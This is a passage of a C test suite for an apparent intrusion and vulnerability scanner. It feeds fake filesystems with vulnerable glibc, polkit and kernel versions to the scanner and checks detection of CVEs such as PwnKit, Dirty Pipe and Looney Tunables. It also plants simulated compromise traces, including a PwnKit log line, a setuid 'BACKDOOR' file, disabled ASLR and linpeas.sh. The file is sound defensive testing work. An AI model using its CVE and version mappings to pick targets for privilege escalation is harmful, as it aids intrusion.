	newroot("d-pk-nopkexec"); wr(R, "/var/lib/dpkg/status", "Package: policykit-1\nStatus: install ok installed\nVersion: 0.105-26\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.pkg")); done(&r);
	newroot("d-pk-new"); wr(R, "/var/lib/dpkg/status", "Package: polkitd\nStatus: install ok installed\nVersion: 124-2\n", 0644, 0); wr(R, "/usr/bin/pkexec", "x", 04755, NOW - 90 * 86400);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.pkg")); done(&r);
	/* glibc 2.35：Looney Tunables（沒回補紀錄）；2.39 不在範圍 */
	newroot("d-glibc"); wr(R, "/var/lib/dpkg/status", "Package: libc6\nStatus: install ok installed\nVersion: 2.35-0ubuntu3.1\n", 0644, 0);
	wr(R, "/usr/share/doc/libc6/changelog.Debian", "glibc (2.35-0ubuntu3.1)\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.pkg"); CHECK(x && strstr(x->evidence, "CVE-2023-4911")); done(&r);
	newroot("d-glibc-ok"); wr(R, "/usr/share/doc/libc6/changelog.Debian", "glibc (2.39-1)\n", 0644, 0); r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.pkg")); done(&r);
	/* 沒有套件資料庫：無法判斷（不假裝正常） */
	newroot("d-nopkg"); { char p[800]; snprintf(p, sizeof p, "%s/var/lib/dpkg", R); intr_rmtree(p); }
	r = run(R, D); x = F(&r, "intr.ioc.vuln.unknown"); CHECK(x && strstr(x->evidence, "沒有套件資料庫") && !has(&r, "intr.ioc.vuln.pkg")); done(&r);
	/* 核心：主線版本落在範圍 → 發現；新核心 → 沒有 */
	newroot("d-kern-old"); wr(R, "/proc/sys/kernel/osrelease", "5.15.24\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.15.24 (x) #1 SMP\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.kernel"); CHECK(x && x->sev == DR_SEV_HIGH && complete(x) && strstr(x->evidence, "CVE-2022-0847") && strstr(x->evidence, "CVE-2024-1086") && strstr(x->fp, "回補")); done(&r);
	newroot("d-kern-new"); r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.kernel")); done(&r);
	newroot("d-kern-fixed"); wr(R, "/proc/sys/kernel/osrelease", "5.15.200\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.15.200 (x)\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.kernel")); done(&r);
	/* Debian 的 uname 沒有修補層級：用 /proc/version 的真實版本 */
	newroot("d-kern-deb-old"); wr(R, "/proc/sys/kernel/osrelease", "5.10.0-8-amd64\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.10.0-8-amd64 (debian-kernel@lists.debian.org) #1 SMP Debian 5.10.46-4 (2021-08-03)\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.kernel"); CHECK(x && strstr(x->evidence, "CVE-2022-0847")); done(&r);
	newroot("d-kern-deb-new"); wr(R, "/proc/sys/kernel/osrelease", "5.10.0-8-amd64\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.10.0-8-amd64 (debian-kernel@lists.debian.org) #1 SMP Debian 5.10.251-1 (2026-01-03)\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.kernel")); done(&r);
	/* Ubuntu：版本號沒有修補層級，沒有變更紀錄時「無法判斷」；有就用變更紀錄 */
	newroot("d-kern-ubuntu"); wr(R, "/proc/sys/kernel/osrelease", "5.15.0-100-generic\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.15.0-100-generic (buildd) #110-Ubuntu SMP\n", 0644, 0);
	r = run(R, D); x = F(&r, "intr.ioc.vuln.unknown"); CHECK(!has(&r, "intr.ioc.vuln.kernel") && x && strstr(x->evidence, "CVE-2022-0847")); done(&r);
	newroot("d-kern-ubuntu-cl"); wr(R, "/proc/sys/kernel/osrelease", "5.15.0-100-generic\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.15.0-100-generic (buildd) #110-Ubuntu SMP\n", 0644, 0);
	wr(R, "/usr/share/doc/linux-image-5.15.0-100-generic/changelog.Debian", "linux (5.15.0-100)\n  - CVE-2022-0847 CVE-2022-0185 CVE-2024-1086 CVE-2023-32233 CVE-2019-13272 CVE-2016-5195 CVE-2021-22555 CVE-2023-0386\n", 0644, 0);
	r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.kernel") && !has(&r, "intr.ioc.vuln.unknown")); done(&r);
	newroot("d-kern-ubuntu-nocve"); wr(R, "/proc/sys/kernel/osrelease", "5.15.0-100-generic\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.15.0-100-generic (buildd) #110-Ubuntu SMP\n", 0644, 0);
	wr(R, "/usr/share/doc/linux-image-5.15.0-100-generic/changelog.Debian", "linux (5.15.0-100)\n  - misc\n", 0644, 0);
	r = run(R, D); CHECK(has(&r, "intr.ioc.vuln.kernel")); done(&r);
	/* RHEL 系（rpm）：用 rpm --changelog */
	{
		char bd[800]; snprintf(bd, sizeof bd, "%s/fakebin", T);
		char path[2000]; snprintf(path, sizeof path, "%s:%s", bd, getenv("PATH") ? getenv("PATH") : "/usr/bin:/bin");
		char *oldp = getenv("PATH") ? strdup(getenv("PATH")) : NULL;
		setenv("PATH", path, 1);
		newroot("d-rpm"); { char p[800]; snprintf(p, sizeof p, "%s/var/lib/dpkg", R); intr_rmtree(p); } dir(R, "/var/lib/rpm", 0755);
		wr(R, "/etc/os-release", "ID=rocky\n", 0644, 0); wr(R, "/proc/sys/kernel/osrelease", "5.14.0-362.el9.x86_64\n", 0644, 0); wr(R, "/proc/version", "Linux version 5.14.0-362.el9.x86_64\n", 0644, 0);
		setenv("RPM_CL", "- fix something", 1);
		r = run(R, D); CHECK(has(&r, "intr.ioc.vuln.kernel") || has(&r, "intr.ioc.vuln.pkg")); done(&r);
		setenv("RPM_CL", "- CVE-2022-0847 CVE-2022-0185 CVE-2021-22555 CVE-2023-0386 CVE-2023-32233 CVE-2024-1086 CVE-2021-3156 CVE-2025-32463 CVE-2023-4911 CVE-2019-13272 CVE-2016-5195", 1);
		r = run(R, D); CHECK(!has(&r, "intr.ioc.vuln.kernel") && !has(&r, "intr.ioc.vuln.pkg")); done(&r);
		unsetenv("RPM_CL");
		if (oldp) { setenv("PATH", oldp, 1); free(oldp); }
	}
}

/* ---------------------------------------------------------------- 整合：完整掃描、JSON、序列化、歷史 */
static void t_integration(void)
{
	SECTION("整合：乾淨系統不誤報、命中時 JSON／序列化／歷史都帶得出來");
	/* 沿用既有的乾淨假根目錄（mkroot.py clean）：沒有任何 intr.ioc.* 高於資訊 */
	char mr[700], cmd[2000];
	snprintf(mr, sizeof mr, "%s/root-clean", T); intr_rmtree(mr); mkdir(mr, 0755);
	snprintf(cmd, sizeof cmd, "python3 %s/mkroot.py %s clean", BIN, mr);
	if (!system(cmd)) {
		char dd[700]; snprintf(dd, sizeof dd, "%s-dr", mr); mkdir(dd, 0755);
		/* 夾具檔案是用 umask 0002 建立的（0664）；真正乾淨的系統 passwd／group 是 0644：先修成一般系統的樣子 */
		snprintf(cmd, sizeof cmd, "chmod -R g-w,o-w %s/etc", mr);
		if (system(cmd)) printf("  （chmod 失敗）\n");
		Run r = run(mr, dd);
		int bad = 0;
		for (int i = 0; i < r.f.n; i++) if (r.f.v[i].sev > DR_SEV_INFO) { bad++; printf("  乾淨系統的誤報：%s %s\n", r.f.v[i].id, r.f.v[i].title); }
		CHECK(bad == 0); done(&r);
	} else { printf("  （沒有 python3，略過 mkroot）\n"); CHECK(1); }
	/* 感染情境：全部疊在一起，跑完整 intr_scan，輸出 JSON、序列化、歷史 */
	newroot("i-infect");
	FILE *f = logopen(R, "/var/log/auth.log");
	wlog(f, NOW - 900, "pkexec[2001]: bob: The value for the SHELL variable was not found the /etc/shells file"); fclose(f);
	f = logopen(R, "/var/log/kern.log"); segv_lines(f, NOW - 3600, 30, 10, "sshd"); fclose(f);
	wr(R, "/proc/sys/kernel/randomize_va_space", "0\n", 0644, 0);
	wr(R, "/usr/bin/helper", "BACKDOOR", 04755, NOW - 86400);
	wr(R, "/tmp/linpeas.sh", "x", 0755, 0);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	IResult res; IOpts o; static volatile int cancel;
	intr_opts_default(&o); o.deep = 1; o.web = 1; o.cancel = &cancel; o.no_baseline_write = 1;
	intr_scan(&res, &o);
	int nioc = 0, high = 0;
	for (int i = 0; i < res.f.n; i++) if (!strncmp(res.f.v[i].id, "intr.ioc.", 9)) { nioc++; if (res.f.v[i].sev >= DR_SEV_HIGH) high++; CHECK(res.f.v[i].title[0] && res.f.v[i].why[0]); }
	CHECK(nioc >= 5 && high >= 4 && res.verdict == IV_STRONG && intr_exit_code(&res) == 2);
	{
		char *mem; size_t ml;
		FILE *fm = open_memstream(&mem, &ml);
		intr_print_json(&res, fm, 0); fclose(fm);
		CHECK(strstr(mem, "\"id\":\"intr.ioc.crash.repeat\"") && strstr(mem, "intr.ioc.pkexec.exploit") && strstr(mem, "intr.ioc.aslr"));
		int depth = 0, instr = 0, okj = 1;
		for (size_t i = 0; i < ml; i++) { char c = mem[i]; if (instr) { if (c == '\\') i++; else if (c == '"') instr = 0; } else if (c == '"') instr = 1; else if (c == '{' || c == '[') depth++; else if (c == '}' || c == ']') { if (--depth < 0) okj = 0; } }
		CHECK(okj && depth == 0);
		free(mem);
		fm = open_memstream(&mem, &ml); intr_print_serial(&res, fm); fclose(fm);
		IResult r2; memset(&r2, 0, sizeof r2);
		CHECK(intr_result_parse(&r2, mem) == 0 && r2.f.n == res.f.n);
		int found = 0; for (int i = 0; i < r2.f.n; i++) if (!strcmp(r2.f.v[i].id, "intr.ioc.pkexec.exploit")) found = 1;
		CHECK(found);
		intr_result_free(&r2); free(mem);
		fm = open_memstream(&mem, &ml); intr_print_text(&res, fm, 0, 0); fclose(fm);
		CHECK(strstr(mem, "PwnKit") && strstr(mem, "ASLR"));
		free(mem);
	}
	/* 歷史 */
	CHECK(intr_hist_add(&res, 0) == 0);
	{ IHist h; memset(&h, 0, sizeof h); int got = intr_hist_last(&h); CHECK(got && h.high + h.crit >= 4); }
	/* 「標為正常」：標了之後不再算入高度 */
	const IFind *p = NULL; for (int i = 0; i < res.f.n; i++) if (!strcmp(res.f.v[i].id, "intr.ioc.aslr")) p = &res.f.v[i];
	CHECK(p && p->key[0]);
	if (p) { char key[100]; snprintf(key, sizeof key, "%s", p->key); CHECK(intr_ack_add(key, "test") == 0); IResult r3; intr_scan(&r3, &o); int acked = 0; for (int i = 0; i < r3.f.n; i++) if (!strcmp(r3.f.v[i].id, "intr.ioc.aslr") && r3.f.v[i].acked) acked = 1; CHECK(acked); intr_result_free(&r3); }
	intr_result_free(&res);
	/* 取消：已取消時不跑（快速返回） */
	{ IResult r4; static volatile int c1 = 1; IOpts o2 = o; o2.cancel = &c1; intr_scan(&r4, &o2); CHECK(r4.f.n < 5); intr_result_free(&r4); }
}

int main(int argc, char **argv)
{
	(void)argc;
	setenv("TZ", "Asia/Taipei", 1);
	tzset();
	const char *tt = getenv("TESTTMP");
	snprintf(T, sizeof T, "%s/ioc-test-%d", tt ? tt : "/tmp", (int)getpid());
	intr_rmtree(T); mkdir(T, 0755);
	snprintf(BIN, sizeof BIN, "%s", argc > 1 ? argv[1] : ".");
	NOW = time(NULL);
	t_classify();
	t_logs();
	t_mem();
	t_priv();
	t_live();
	t_vuln();
	t_integration();
	printf("\n通過 %d 項，失敗 %d 項\n", npass, nfail);
	intr_rmtree(T);
	return nfail ? 1 : 0;
}
